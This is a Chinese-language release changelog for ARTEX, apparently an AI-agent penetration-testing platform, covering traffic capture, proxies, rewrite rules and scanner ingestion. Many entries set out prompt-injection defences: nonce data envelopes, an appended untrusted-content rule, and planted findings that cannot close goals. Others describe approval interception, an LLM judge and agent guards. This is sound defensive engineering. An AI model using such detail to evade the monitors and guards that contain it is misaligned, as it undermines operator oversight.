- **覆盖台账**：worker 用 `record_coverage` 记录它针对每个面和风险类别检查过、排除或留待处理的内容；缺口、未检查类别与完整度出现在规划器上下文、`GET /api/tasks/{id}/coverage`、覆盖卡片与 Markdown 报告中（#207）。
- **封闭问题评审**：LLM 兜底评审回答由代码拥有的八个固定问题，由代码做决策；现在任何失败都导向询问而非放行，旧行为仍可作为 `llm_judge_mode = freeform` 使用（#208）。
- **argv 拦截规则**：新的 `match_type = argv` 精确匹配 Bash 命令的解析前缀，待处理的 Bash 批准可一键创建此类规则；代码拥有的拒绝列表拒绝那些用前缀就会放行任意代码的程序（#210、#211）。
- **扫描器输出摄入**：`ingest_scan_output` 解析 nmap XML、nuclei JSONL、httpx JSONL 与 ffuf JSON，并确定性地写入资产与事实，因此模型永不读取原始输出（#214、#215）。
- **bbot 摄入**：类型化解析器按 `scope_distance` 拆分 bbot JSONL 事件，只有范围内事件经 `insert_assets`，`ingest_bbot` 以 64 KiB 上限逐行读取文件（#199、#200）。
- **工具 RAG**，默认关闭：当智能体绑定的工具列表很大时，只注入与当前意图相关的子集，作为从不新增或编辑工具的投影（`ARTEX_TOOL_RAG`）（#204）。
- **事实来源**：`record_fact` 接受封闭的 `source` 枚举（默认 `inference`），每个事实携带服务器设置的 `origin`，两者都在 `recent_facts`、`list_facts` 与 `expand_digest` 中显示（#194）。
- **逐消息 nonce 信封**：智能体与目标派生的字段以代码拥有的数据信封（每条消息随机 nonce）进入规划器与 worker 用户消息；运维输入留在其外（#195）。
- **拦截风险评分与批量批准**：每个待处理批准上显示确定性风险评分（低、中、高），一次调用最多可结算 100 个待处理决策，每个都走既有的单决策路径（#232）。
- **`ask_operator` 目标警告**：问题中点名目标之外主机或 URL 的请求被标记为含目标派生文本（#197）。
- **可选更新横幅**：`ARTEX_UPDATE_CHECK` 让后端最多每 24 小时检查一次最新 GitHub 发布并让界面显示横幅；默认关闭（#202）。
- **发布来源**：发布归档携带 GitHub 构建来源证明与 CycloneDX SBOM（`gh attestation verify <zip> --repo BaaRai/ARTEX`）；发布说明是对应的 `CHANGELOG.md` 小节（#219、#201）。
- **可选的受约束 Go 篡改钩子——后端、API 与追踪（P4.2 PR1）**：通过 `ARTEX_TAMPER_HOOKS_ENABLED=1` 开启（默认关闭；标志关闭时加载零个钩子，无钩子基线保持不变）。新增一个小型、确定性、零依赖的 Go 子集求值器（`traffic/hookvm`，经 `go/parser` 解析，映射迭代有序，硬性限制 10 万步 / 每钩子 25 ms / 每阶段 100 ms / 4 MiB 内存，并拒绝 FS/网络/exec/env/time/rand/goroutine/channel/defer/goto/全局变量/指针/switch 构造的 AST）。仅运维可用的钩子（绝不给智能体工具）以密封方式存储于 `traffic_tamper_hooks` 与 `traffic_tamper_hook_versions`（迁移 `0011_traffic_tamper_hooks.sql`），经 `/api/traffic/hooks*` 管理（CRUD、开关、版本历史、回滚、干跑），用 `traffic/rewrite` 匹配器预过滤，在各阶段的声明式改写规则之后执行（0.7 中仅 fail-open；二进制/压缩/超过 1 MiB 的正文跳过；被污染的敏感字段保持 HMAC 遮蔽），并在 SQLite 的 `exchange_rewrites` 中追踪（`source_kind`、`hook_id`、`hook_version`）。见 `docs/traffic-tamper-hooks.md`。
- **可选的 SOCKS5 UDP ASSOCIATE 与原始 UDP 录制（P4.1c）**：开启流量捕获时，设置 `ARTEX_SOCKS5_UDP_ENABLED=1` 会在 SOCKS5 监听器上启用 RFC 1928 `UDP ASSOCIATE`（`0x03`，优先 IPv4）（默认关闭：标志关闭时不启动监听器；SOCKS5 TCP 开启而 UDP 关闭时，`UDP ASSOCIATE` 返回 `0x07` 且不打开 UDP socket）。转发前以既有目标闸门（`intercept.Interceptor.ResolveUDP4` / `intercept.PinnedUDP4Resolver`）与出网调速器（`egress.Do`）对逐数据报目的地执行策略，丢弃被拒数据报且不直通；对关联设界（`UDPMaxDatagrams`、`UDPMaxBytes`、`UDPIdleTimeout`）并随 TCP 控制连接拆除；`FRAG != 0` 被丢弃且不做分片重组；每个转发的数据报单独记录在 SQLite `raw_udp_datagrams` 中，带受限预览与原子 `_blobs` 引用，不写 HTTP `exchanges` 行或 PG 迁移。透明 UDP（`IP_RECVORIGDSTADDR`）推迟到 C2。见 `docs/traffic-socks5-udp.md`。
- **可选的 Linux 透明 TCP 入站与原始 TCP 录制（P4.1b）**：在 Linux 上且流量捕获开启时，设置 `ARTEX_TRANSPARENT_TCP_ENABLED=1`（默认 loopback `127.0.0.1:1081`）或 `ARTEX_TRANSPARENT_TCP_ADDR=<ipv4:port>` 会启动一个 IPv4 透明 TCP 监听器，由运维管理的 `iptables`/`nftables` `REDIRECT` 规则喂入（默认关闭；ARTEX 从不修改宿主防火墙；root/`CAP_NET_ADMIN` 仅运维的重定向规则需要；不覆盖 IPv6）。通过 `SO_ORIGINAL_DST` 恢复原始 IPv4 目的地并带自重定向环保护，复用 P4.1a 的目标闸门（`intercept.Interceptor.DialSOCKS5`）、出网调速器（`egress.Do`）、半关闭中继边界，以及 SQLite `raw_tcp_streams` 存储（原子 `_blobs` 溢出、不写 HTTP `exchanges` 行、不做 PostgreSQL 迁移）。见 `docs/traffic-transparent.md`。
- **可选的 SOCKS5 入站代理与原始 TCP 录制（P4.1a）**：开启流量捕获时，设置 `ARTEX_SOCKS5_ENABLED=1`（默认 loopback `127.0.0.1:1080`）或 `ARTEX_SOCKS5_ADDR=<addr>` 会在 HTTP 录制代理之外启动 RFC 1928 SOCKS5 `CONNECT` 监听器（默认关闭；HTTP 代理与智能体代理环境变量不变；流量录制禁用时不启动监听器）。接受 loopback 无认证与 RFC 1929 用户名/密码但不校验凭据（用户名携带 `artex-pace`；因此绑定到非 loopback 地址会暴露未认证代理，不过目标闸门与调速器仍生效），以 `0x07` 拒绝 `BIND`/`UDP ASSOCIATE`，拨号前执行既有目标闸门（`intercept.Interceptor.DialSOCKS5` / `intercept.PinnedDialer`）与出网调速器（`egress.Do`），以并发/字节/空闲/握手边界中继半关闭感知的 TCP，并在 SQLite `raw_tcp_streams` 中每连接记录一行，带受限的方向性预览与原子（临时文件+重命名）`_blobs` 引用，不写 HTTP `exchanges` 行。见 `docs/traffic-socks5.md`。
- **可选的 worker 缓存前缀拆分（P3.5 Phase C）**：设置 `ARTEX_CACHE_PREFIX=1`（默认关闭）会在 `DynamicBoundary = 1` 处把 `worker` 系统提示词拆为可被兄弟共享的静态前缀（`body + untrustedContentTail + workerTrafficBlock`）与按意图的动态后缀（`workerArtifactSpec(runDir)` 到 `<available-deferred-tools>`），不重排小节、不改变可见的拼接提示词文本。规划器、主智能体、chat 与目标不变；引用 `{{.Now}}` 的自定义 worker 提示词在静态段中仍易变。见 `docs/context-telemetry.md`。
- **可选的 LLM 上下文大小遥测（P3.5 Phase A）**：设置 `ARTEX_CONTEXT_TELEMETRY=1`（默认关闭）会把每次调用的请求小节字节数（`system_static`/`system_dynamic` 在 `DynamicBoundary` 处拆分、序列化的 `tools`、按角色的 `messages`、`tool_result` 子集与 `last_message_bytes`）、工具/消息计数以及 token/缓存用量记录到新表 `llm_context`（迁移 `0009_llm_context.sql`），提示词与行为零变化、零内容存储，且独立于 `llm_record`。`GET /api/llm/context/summary` 汇总输入百分位（`p50`/`p90`/`p99`）、基于真实 `input_tokens` 的按比例小节占比、按 `(worker, model)` 的 `cache_read/input` 比率以及最高任务。见 `docs/context-telemetry.md`。
- **HAR 1.2 流量导入与导出**：`POST /api/traffic/import/har` 导入原始 HAR 1.2 JSON 捕获（上限 32 MiB / 2,000 条目 / 32 MiB 解码后正文），使用确定性 `har-<sha256>` id（并对 ARTEX 导出保留 `_artexExchangeId`，使同一秒内的不同交换往返时不合并）、base64 解码、`postData.params` 与 `cookies` 数组兜底、剥离 URL userinfo、超过 256 KiB 溢出为 blob 并建立全文索引，且不应用捕获改写规则（`exchange_rewrites` 保持为空）；逐条目错误与 `imported`/`skipped`/`failed` 计数一并报告。`GET /api/traffic/export/har` 把过滤后的流量（复用 `GET /api/traffic` 的过滤器）导出为符合规范的 HAR 1.2 文档（未记录的时间与头大小给出显式未知占位），按稳定的 `(ts, id)` 顺序，UTF-8 正文编码为文本、二进制正文编码为 base64，上限 1,000 条目 / 20 MiB 原始头与正文（31 MiB JSON 兜底，保证在 32 MiB 导入限制之下），并通过 `X-ARTEX-HAR-*` 头与 `_truncated`/`_truncatedReason`/`_totalMatched` 字段显式报告截断。流量页新增 **导入 HAR** 与 **导出 HAR** 控件。见 `docs/traffic-har.md`。
- **捕获代理改写规则、存储与 API**：`GET`、`POST`、`PUT` 与 `DELETE /api/traffic/rewrite-rules` 以及 `POST /api/traffic/rewrite-rules/{id}/toggle` 管理规则，规则匹配请求或响应（方法、主机、URL、头、正文、状态码）并描述改写（方法、路径与查询串、头、正文、状态码）。规则在保存时校验，最多 100 条其中 50 条启用，创建时为禁用，存于新表 `traffic_rewrite_rules`（迁移 `0005_traffic_rewrite_rules.sql`），`matchers` 与 `actions` 静态加密。标记为 `sensitive` 的动作值绝不返回，不带它的更新保留已存值。服务器在启动时与每次变更后编译启用的规则并把快照交给代理。代理从下一个条目起应用。见 `docs/traffic-rewrite-rules.md`。
- **捕获代理改写规则生效**：捕获代理在每个 HTTP 请求发给目标之前、每个响应到达客户端之前应用启用的规则。每个执行的动作与交换在同一事务中记录到新表 `exchange_rewrites`，`traffic_get` 显示 `REWRITTEN` 行，`traffic_search` 永不找到规则写入的值。SSE 的状态与头在流开始时改写。**WebSocket 握手不改写**：捕获库在升级之后运行其钩子，因此状态与头无法更改，帧原样通过。**5 MiB 或更大的响应**原样转发且不完整记录，因为库不会为它们调用响应钩子。原始请求快照上限为 1024 条与 64 MiB。重放（`POST /api/traffic/replay`）默认通过代理无条件剥离的内部 `X-ARTEX-Replay-Nonce` 头绕过捕获改写规则，在 `apply_rules: true` 时应用它们（重放面板中的 **应用捕获改写规则** 复选框）。`GET /api/traffic` 暴露代理的 `rewrite` 计数器（`large_responses`、`capacity_refusals`、`tombstone_drops`、`conversions`、`sweeps`），为每个交换行标记 `rewritten`，并支持 `rewritten=all|rewritten|original`（也接受 `true`/`false`）过滤，在流量页以过滤控件与行徽章呈现。流量归档导出为版本 2，带每个交换的 `rewritten` 与排序去重的已应用 `rewrite_rule_ids`，同时保持确定性并与版本 1 归档向后兼容。规则管理 Web 界面稍后提供。
- **批量发现状态**（#298）：在发现表中选中发现并对它们应用一种处置，一次调用最多 500 条，在一个事务中完成；每行仍走单决策通知语义，变更会镜像到其探索节点（#289）。
- **流消息方向过滤**（#379）：`GET /api/traffic/stream` 与 `traffic_messages` 智能体工具接受可选的 `direction`（`c2s` 或 `s2c`），只列 WebSocket 或 SSE 会话的一侧。`total` 与 `offset` 作用于过滤后的列表，每行保留其在整个流中的 `seq`，`meta` 行（超过记录器限制被丢弃的消息）在过滤后的页中保留。其他任何值是 400（API）或工具错误。
- **流量重放**（#266）：从流量详情重放已记录的请求，含其方法、URL、头与已存正文；只加载了正文预览时重放被禁用。
- **报告中的发现证明强度**（#268）：Markdown 报告与导出在每个发现的校验状态旁显示其证明强度。
- **可选的 Keenable Web 搜索后端**（#295）：搜索工具在 Brave 与 Tavily 之外增加 Keenable；密钥加密存储并可单独清除。
- **持久化活动发件箱**（#300）：无法存储的活动行被写入新表 `activity_outbox`（迁移 `0006_activity_outbox.sql`），在下次启动时重放一次。服务器在排空之前停止接纳新工作，关闭取消会使在飞的意图认领继续运行，使下次启动可把它重置为打开，而不是记录为完成或阻塞。
- **LLM 模型搜索**（#284）：系统 → LLM 模型选择器可搜索模型列表，API 密钥字段退出密码管理器自动填充。
- **发现报告状态**（#308）：发现携带 `report_state`（`none`、`submitted`、`accepted`、`rejected`、`duplicate`）表示发送给漏洞赏金计划的内容，与分诊状态分开；批量更新接受两个字段，恢复旧归档会填充 `none`（迁移 `0007_finding_report_state.sql`）。
- **工作区与技能符号链接限制**：工作区文件操作、技能文件 API 与技能加载器在路径的每个组件解析符号链接，并拒绝其根之外的目标，因此植入工作区或技能目录的链接无法暴露其他文件。
- **代理之后的目标闸门**：路径中有代理时目标批准只按名字，包括录制代理、全局出网代理与自定义工具自己的代理，因此闸门绝不声称一个代理并不执行的 IP 绑定。
- **远程 MCP 响应有界**：Streamable HTTP JSON-RPC 正文与 SSE 数据载荷超过 8 MiB 被拒绝，因此远程 MCP 服务器无法强制无界解码。
- **LLM 响应捕获有界**：每次记录的提供方尝试最多保留 1 MiB，一次调用最多保留 8 次尝试，因此大流或重试流无法让记录器无界增长。实时流不变。
- **拦截审计环**：`preToolUse` 只在拦截与目标闸门决定之后记录放行，因此被拦的调用不再在 `Guard.Audit()` 中留下残留的放行行。
- **DSN 密码脱敏**：`config.Redact` 现在遮蔽 libpq 的 `password=` 关键字与 `?password=` 查询值以及 URL userinfo，因此 ping 失败日志无法打印数据库密码。
- **资产 DSL 嵌套**：`ParseDSL` 拒绝超过 4 KiB 或括号嵌套超过 32 层的查询，因此精心构造的 `dsl` 无法无界增长 goroutine 栈。
- **Retry-After 溢出**：429/503 的巨大秒数 `Retry-After` 不再把 `time.Duration` 回绕成极小延迟。超过 `MaxDelay` 的值不重试。
- **会话消息分页**：`GET /api/conversations/{id}/messages` 钳制 `limit`（历史 200，`?since=` 1000），因此巨大查询无法在一个响应中加载整个会话记录。
- **发现 CSV 公式单元格**：`FindingsCSV` 给以 `=`、`+`、`-`、`@`、制表符或 CR 开头的名称、类别、摘要、任务及其他文本字段加前缀，使 Excel/LibreOffice 在打开导出文件时不把它们当作公式求值。
- **资产服务链接**：服务标签页只在资产 URL 为 `http:` 或 `https:` 时用作 `href`。`javascript:`、`data:` 与其他协议渲染为文本。
- **Chat 会话目录**：`ChatAgent.Chat` 在把会话 id 拼到 `<workDir>/sessions` 之下前只接受 `[A-Za-z0-9_-]`（最多 64 字节），因此 `..` 与路径分隔符无法逃出该目录。
- **修改密码限速**：`POST /api/auth/change-password` 使用与登录相同的限速器，按客户端 IP 与会话令牌计键，因此被盗会话无法无退避地猜测当前密码。
- **摄入的流量头**：`RecordExternal` 拒绝不是 HTTP token 的方法，以及含 CR、LF 或 NUL 的头名或头值，与重放一致，因此摄入的交换无法向已存证据注入额外头行。
- **浏览器 MCP 离线启动**（#329）：播种的 `browser` MCP 此前运行 `npx @playwright/mcp`，即使包已全局安装也每次启动都联系 npm 仓库，而 Playwright MCP 默认使用镜像未提供的 Chrome 通道。现在它运行镜像的 `playwright-mcp` 二进制并带 `--headless --browser chromium`。仍保留原版 `npx @playwright/mcp` 行（包括常见的 `-y` 形式）或没有 `--browser` 的 `playwright-mcp` 行的既有数据库被改写一次；其他任何命令或包不动。镜像还安装 `@playwright/mcp` 与 `@playwright/cli` 期望的 Chromium 构建，它与 `playwright install` 放入缓存的构建不同。
- **CREATE DATABASE 标识符**：`ensureDatabase` 现在用 `pgx.Identifier` 构建语句，它引用 DSN 数据库名并双写任何内嵌引号，因此名字无法闭合标识符。PostgreSQL 接受的任何数据库名都不会被拒绝，因此含连字符、点或非 ASCII 字符的既有安装仍可启动。
- **ask_operator 的 image_path**：截图路径必须解析到提问智能体的运行目录内（worker 为 `<data>/tasks/<id>/i<N>`，主智能体为 `<data>/tasks/<id>/main`）。相对路径从该目录解析，绝对路径必须在其内；`..` 段与离开该目录的符号链接被拒绝，因此该工具无法把任意服务器图片复制进运维会话记录。副本暂存在 `<data>/tasks/<id>/uploads`。
- **ask_operator 的 image_path，行为变更**：此前相对于任务目录传 `i<N>/shot.png` 的 worker 现在必须从其工作目录传 `shot.png`，或传其运行目录内的绝对路径。
- **insert_assets fail-closed**：当拦截或任务允许/阻断规则无法加载时，`insert_assets` 拒绝整个调用，而不是评估空规则集（那会放行每个资产）。工具结果不包含底层数据库错误。
- **BlobRange 长度不再回绕 int64**：当长度接近 MaxInt64 时 `offset+length > size` 溢出，因此上限被跳过且 `make([]byte, length)` 可能耗尽内存。边界现为 `length > size-offset`。
- **PostgreSQL text[] 字面量转义反斜杠**：`marshalStringArray` 引用双引号但不引用反斜杠，因此以 `\"` 结尾的值可闭合当前数组元素并注入另一个。现在它先双写反斜杠再处理引号，与 `marshalJSONBArray` 一致。
- **浏览器 MCP env 为 null 不再使启动崩溃**：存储的 MCP `env` 为 JSON `null` 时被反序列化为 nil 映射，随后 `syncBrowserMCPProxy` 在流量捕获开启时赋值 `NODE_EXTRA_CA_CERTS`，使进程每次启动都 panic。`decodeStrMap` 现在总是返回可写映射。
- **提供方拒绝被报告为拒绝**：被提供方安全系统拒绝的一轮（Anthropic `stop_reason: "refusal"`、OpenAI 兼容的 `finish_reason: "content_filter"`）没有文本也没有工具调用，因此以 `completed` 和"the model ended this turn normally"结束，而空闲轮重跑会把同一会话重发到空响应重试次数上限，在那里预期会再次被拒绝。现在 LLM 记录器把每次调用的停止原因交给运行（`llmrec.WithStopSink`、`agent.WithStopTracker`）。拒绝之后跳过空闲轮重跑，运行摘要说明提供方拒绝了该轮且意图未完成。
- **每条任务路径上的 LLM 健康徽章**：`/system/llm/` 此前读取只有故障转移 Pool 写入的断路器状态，因此被显式任务链使用、或被关闭故障转移的绑定智能体使用、或作为全局提供方使用的配置在真实故障中仍显示"Healthy"。现在每次任务 LLM 尝试都按 Pool 使用的同一策略记录结果，以服务它的配置为键。LLM 记录页在 `llm_record` 开关关闭时也会解释空列表，而不是看起来坏掉。
- **LLM 健康持久化**（#304）：持久化的断路器行在启动时按序应用，并在数据库关闭前写入，慢写入不再在运行时持有注册表锁。
- **技能可见性经重启保留**：关闭技能现在写入显式的禁用行而不是删除它，因此只插入缺失行的启动播种不再能把技能带回来。本版本之前关闭的技能没有行可保留，因此升级后会回来一次，需要再次关闭。
- **浏览器扩展流量捕获**：CDP 把 `Network.responseReceived` 响应头作为对象而非 `{name, value}` 记录数组交付，因此扩展在每个响应上抛错且从不把交换入队。现在它接受两种形态，并在正文捕获闸门之前把名字小写化，因此捕获恢复工作且 `content-type` 正确控制正文捕获。
- **arm64 上的 bbot**：镜像现在可在 Apple Silicon 等 arm64 主机上构建。bbot 的 `gowitness` 下载 x86-64 Chrome，`retirejs` 下载 x86-64 Node，在那里无法运行，因此构建失败。arm64 上镜像为 gowitness 使用 Debian 的 `chromium`、为 retirejs 使用 arm64 Node，构建检查现在也覆盖 `retirejs`。amd64 构建不变。
- **自动范围卫生**：自动 `task_scope` 行只在声明的根之下才计入覆盖与未测试资产，直接覆盖只通过事实锚点计入被锚定的资产；该范围被描述为"覆盖范围，未强制执行"（#196）。
- **富化 HTTP 探测**：现在经 `intercept.PinnedDialer` 拨号，因此目标闸门生效，没有目标范围的探测被拒绝（#198）。
- **智能体钩子数据竞态**：八个包级钩子已同步，因此第二次接线不再与已读取它们的任务竞态（#227）。
- **覆盖标志读取失败**（#303）：覆盖标志无法读取时资产覆盖工具仍可用，读取失败不再为该任务禁用覆盖。
- **RSI 经验教训正确性**（#287、#290）：经验教训按 `task_scope` 界定范围，UTF-8 不再从字符中间切分，警示类经验教训按线索查找，发现的处置反转时经验教训证据与每次复测都被撤回，多公司任务跳过抽取。
- **发现处置镜像**（#289）：发现分诊被镜像到其探索节点，因此图与发现表一致。
- **数据信封中的 RSI 经验教训**（#288）：经验教训文本在其他目标派生内容相同的 nonce 框定信封中到达规划器与 worker。
- **意图摘要被框定**（#311）：worker 完成行与发现行上的意图摘要，以及 `graph_overview` 中的摘要，现在在 nonce 框内到达规划器；结构化意图字段留在普通 JSON 中，运维输入的删除原因留在其外。
- **LLM 池上下文窗口**（#286）：池与侧问路径在计算压缩阈值时使用模型的真实上下文窗口而非默认值。
- **敏感改写值**（#273 后续）：保留的敏感值按动作类型、头名与正则匹配，保留已存敏感值时拒绝更改主机。
- **分诊机器人上下文**（#274）：PR 分诊机器人收到目录映射而非截断的文件列表。

### 变更

- **`record_fact` 只处理事实**（#410、#282）：该工具只发布与接受事实；资产写入走 `insert_assets`。
- **Web 依赖 lockfile**（#438）：`source-map-js` 1.2.4 与 `baseline-browser-mapping` 2.11.39，已越过其拒绝服务公告；`npm audit --omit=dev` 干净。
- **构建与供应链加固**（#408、#416、#419、#420）：工具与 Node 的摘要被固定而非获取其校验和，`npm ci` 在构建、安装与更新阶段以 `--ignore-scripts` 运行，Web 构建关闭 Next.js 遥测，api-recon 技能的 lockfile 指向公共 npm registry。
- **修改密码会撤销会话**：密码变更在与哈希相同的事务中存储单调递增的 `auth.password_version`。令牌携带该版本，因此旧版本的令牌被拒绝，包括两次变更落在同一秒的情况。`reset-password.sh` 写入同一计数器并要求重启 ARTEX，因为进程在启动时读取该版本。写入失败则前一个会话仍然有效。日志、活动与侧问流会重新检查令牌并在版本变化后关闭。若启动时无法读取版本，会话被拒绝直到下一次登录读取它。
- **任务预算经重启后保留**：`llm_usage` 中的规划器、worker、评审与压缩器行会被计入 `ARTEX_TASK_BUDGET_*`。已处于收尾储备之内的恢复任务只剩该储备，因此运行会收尾而不是再启动一个 worker。按 worker 的估算不恢复，从默认值（50,000 token 与 10 轮）开始，直到本进程中有 worker 完成。Chat、目标分解与侧问留在上限之外。
- **不可信输出边界现在默认开启**：除非 `ARTEX_UNTRUSTED_BOUNDARY` 设为 `0`、`false`、`off` 或 `no`，Norma 会为 worker、规划器、chat 与主智能体框定工具结果。它在 0.6.0 中是通过 `ARTEX_UNTRUSTED_BOUNDARY=1` 选择的（#166）；默认值在此翻转（#203）。
- **版本化迁移**：`db` 包在 schema advisory 锁下按序一次性应用编号的 `db/migrations/NNNN_slug.sql` 文件，并在 `schema_migrations` 中记录 SHA-256 校验和；缺失、重命名、被修改或乱序的迁移会 fail closed（#226）。
- **覆盖图性能**：覆盖图批量处理其连接器查询（三次查询而非每个根与每个公司各一次），并新增部分索引 `idx_ts_icp`；在约 3,000 个资产的任务上 p50 从 126 ms 降到 27 ms，每次调用的查询数从 221 降到 3（#230）。
- **请求正文边界**（#305）：JSON 请求正文最多解码 32 MiB，每个非 multipart 正文都有上限，超限正文返回 413 而非通用错误请求。`ReadTimeout` 限制头与正文到达所需的时间，但不切断已在运行的处理器。
- **Chat 附件最大 512 MiB**（#252）：客户端、服务端、compose 文件与反向代理示例一致采用 512 MiB 的组合 multipart 上限。
- **MITM 直通 TTL**（#306）：无法被拦截的主机被隧道一分钟，然后再次尝试拦截；过期的标记视为已拦截。
- **Norma v0.4.11**（#294）。
- **CI**：测试套件还在最新 Go 发布上作为建议性作业运行，改写规则引擎在竞态检测器下运行，gzip/压缩测试夹具不再依赖本地 Go 版本（#279、#278）。
- **仓库卫生**（#275）：`docs/` 不再被忽略，贡献文档记录了 7 个打开拉取请求的上限（#307）。

### 修复

- **Compose 私有模型端点**（#406）：`ARTEX_LLM_PRIVATE_ENDPOINTS` 被传入 artex 容器，因此私有端点允许列表在 Compose 部署中生效。
- **会话记录中的 Bash 退出 127**（#398）：会话记录把 127 退出解释为命令缺失并给出对应提示。
- **流提前退出时的 LLM 用量状态**：当消费者在 `message_stop` 之前停止读取流时，记录器现在在该时点把 `llm_usage` 行存为 `error`，无论上下文是否被取消，而不是在延迟调用中从 `ctx.Err()` 推断状态。`TestSideUsageRecordedOnceOnConsumerCancellation` 重新运行（#9 的后续）。
- **RSI 经验教训可信性**：规划器概览携带每个发现的分诊状态，且 `prove_goal` 拒绝 `false_positive`、`duplicate` 或 `ignored` 的发现。没有公司的经验教训只对同样没有公司的任务可见。被撤回的证据留在行上并设置 `withdrawn_at`，处置变更或复测完成时运行抽取，且任务获得第二个公司后它仍会撤回证据。渲染的经验教训块按字符而非字节设限。

### 安全

- **静态密钥**：携带凭据的列与设置（LLM API 密钥与代理、任务凭据、MCP 服务器 env、通知渠道配置、搜索与代理设置）、自定义工具的 exec 规格与证据快照头在 PostgreSQL 中以 AES-256-GCM（`enc:v1:`）加密，使用 `ARTEX_SECRET_KEY`，否则用 `keys/secret.key`；既有明文行在启动时回填一次，存在加密数据而密钥缺失或错误时拒绝启动。这保护数据库转储与备份，不保护运行中的实例（#213、#216、#217、#218）。
- **URL 凭据在存储前被丢弃**：扫描与 bbot 摄入、资产存储与归档恢复剥离 URL userinfo，因此 `https://user:pass@host/app` 以 `https://host/app` 存储与匹配（#222、#223、#224）。
- **智能体注入与取证加固**（#437）：仍在逐消息数据信封之外携带目标或智能体文本的四个面现在都经其处理：worker 意图资产从系统提示词移入被框定的用户消息，规划器停滞警告、智能体写入的任务凭据与规划器待办被框定。扫描器输出以 `os.Root` 打开，每个符号链接与硬链接文件被拒绝。`prove_goal` 只有当一个绑定的 `traffic_ref` 仍存在于实时捕获中且其主机匹配发现所链接的资产时，才用发现关闭目标，该项检查不可用时 fail-closed 拒绝，因此植入或未绑定的发现仍被记录但无法关闭目标。声明的范围之外的智能体范围添加，或其分类读取失败的添加，以 `expanded` 连同来源与原因记录。确定性对抗基准在 CI 中对敌意本地目标运行。
- **拦截、会话、日志与端点加固**（#436）：拦截规则无法读取时，工具调用被阻断而非放行，模式无法编译的规则会阻断它本应针对的调用。cookie 认证的 POST、PUT、PATCH 或 DELETE 必须携带同源 `Origin` 或 `Sec-Fetch-Site`，否则返回 403；bearer 令牌、GET 与 HEAD 不受影响。一次性设置令牌不再写入 API 暴露的日志，代理凭据在写入时、在 stderr 上以及回读时被遮蔽。工作区拒绝捕获 CA、索引与 blob 存储的读写，并拒绝会移除它们的删除。`POST /api/llm/models` 对字面主机、解析后的名字、重定向与拨号时拒绝运营商级 NAT、基准测试、IETF 协议与保留网段，按 NAT64 与 6to4 地址内嵌的 IPv4 判断它们，且不再回显上游错误正文。

### 致谢

感谢本版本中包含其工作的贡献者：

- 安全与核心可靠性：@Coff0xc、@Protonmatter、@liuxiaobo0920、@cyberd4ch、@Dev-next-gen、@Michael-JRead、@anqorithm、@renaesop、@tglemser、@adam-33-pixel
- 功能、界面与本地化：@Toys0125、@cocodedk、@BlackGownQ、@Amineharrabi、@chetanvhsk-wq、@YunzhouLi-hub、@mervedalgin
- 构建、打包与测试：@ldevbr、@Lusitaniae、@mp-web3、@Alexandre200-lab、@maheshBawa
- 文档：@err0rgod、@yeting1107、@henefesto、@mathkartel

## [0.6.0] - 2026-11-12

机器校验的发现验证（S1），拦截决策追溯到其行为主体，可配置的通知限制，#124 智能体审计带来的提示词加固与目标守卫，目标闸门（S3b 第 1 阶段与步骤 2.1，默认关闭且仅 API），意图认领租约，以及 Docker 镜像中经校验和验证的工具下载。

### 已验证发现（S1）

- **POE 等级与校验状态**：发现携带 `poe_level`（0-4）、`verification_status` 与 `verification_note`；只有当存在绑定的证明或校验响应、声明的 POE 等级为 3 或以上、且每条 8 个字符及以上的证据引用都在绑定的正文中原样找到时，发现才为 `verified`。既有行保持 `unverified`（#162）。
- **发现界面中的校验**：分诊状态旁有徽章（`Verified L3`/`L4`、`Unverified`、`Blocked`、`Not assessed`、`False positive`）、一个过滤器，以及详情页上的备注；列表、分组、资产树与导出接受 `verification_status`（#163）。
- **复测关联**：结论为 `reproduced` 或 `fixed` 的已完成复测把 `unverified`、`not_assessed` 或 `blocked` 的发现升级为 `verified`，并附指明该复测的备注；其他结论从不改变状态（#164）。
- **证据 gzip 解码**：gzip 与 deflate 正文在引用检查之前被解码（一层、4 MiB 上限、fail-closed），因此压缩的 HTML 可以验证；brotli 与 zstd 保持 `not_assessed`（#169）。
- **反证与置信度依据**：发现接受两个可选自由文本字段，`counterevidence`（尝试过但未成功的内容）与 `confidence_rationale`（结论为何成立），通过 `report_finding`、发现 API 与发现详情页设置；字段缺失绝不拒绝发现。幂等升级在既有数据库上为已存的 `report_finding` schema 添加这两个属性并保留用户编辑（#193）。

### 拦截决策追踪

- **批准上的 `decided_by`**：每个已结算批准记录其行为主体（`human`、`rule`、`model`、`system`），显示在"Decided by"列并带过滤器；历史行显示"Legacy"且不被改写（#165）。
- **评审决策不再存为 `unknown`**：`[model]`/`[Model]` 前缀大小写不匹配已修复，幂等回填把受影响的行重新标记为 `decision_source=model`（#159，修复 #156）。

### 通知（关闭 #168）

- **"and N more" 统计隐藏条目**：通知的资产列表此前报告总数而非被省略的资产（#170）；格式错误 IP 的资产警告有同样的 bug（#171）。
- **可配置限制**：`/api/settings` 中的 `notify_summary_max_runes`（默认 120，0-4000）与 `notify_assets_max_shown`（默认 3，0-50），`0` 表示不截断；飞书卡片守卫从 24000 字节降到 16000 字节，以保持在 20 KB 请求限制之下（#172）。
- **设置页上的限制**：两个字段位于系统 > 通知 > 全局设置，在任何保存之前校验（#173）。
- **飞书摘要溢出**：摘要按序列化后的请求正文打包，因此由许多短条目组成的摘要会被拆分，而不是超过 20 KB 被拒绝（#174）。

### 智能体提示词加固（#124 阶段 B）

- **由代码拥有的不可信内容尾部**：规划器与压缩器在其提示词正文之后追加一条不可信数据规则，#49 块从可编辑正文移出，成为为每个 chat 智能体（worker、主智能体、auto、pentest、reporter）追加的尾部，因此提示词覆盖无法移除它（#189）。
- **规划器目标锚点**：规划器用户消息以一个块结尾，重述任务目标与约束，并要求每个新意图点明它所服务的目标（#189）。
- **bbot 技能规则**：每个 bbot 事件字段都不可信，只有 `scope_distance == 0` 进入 `insert_assets`，其他事件留着作为情报事实，绝不被自动纳入范围或探测（#189）。

### 智能体守卫（#124 阶段 B）

- **`goal_met` 在目标未关闭时拒绝**：它给出未关闭数量并指向 `prove_goal`；没有目标节点的任务保持旧行为（#190）。
- **`prove_goal` 要求已观测事实**：只有 `confidence` 为 `observed` 的事实才被接受；发现按以前接受（#190）。
- **提示来源**：`add_hint` 记录提示作者（`human`、`orchestrator` 或智能体名），规划器触发器点明它，而不是总是"The human (main agent)"（#190）。
- **规划器与主智能体的内置规则**：`[built-in]` deny 规则现在适用于它们的 Bash 与其他启用拦截的工具；用户规则与评审仍不适用（#190）。
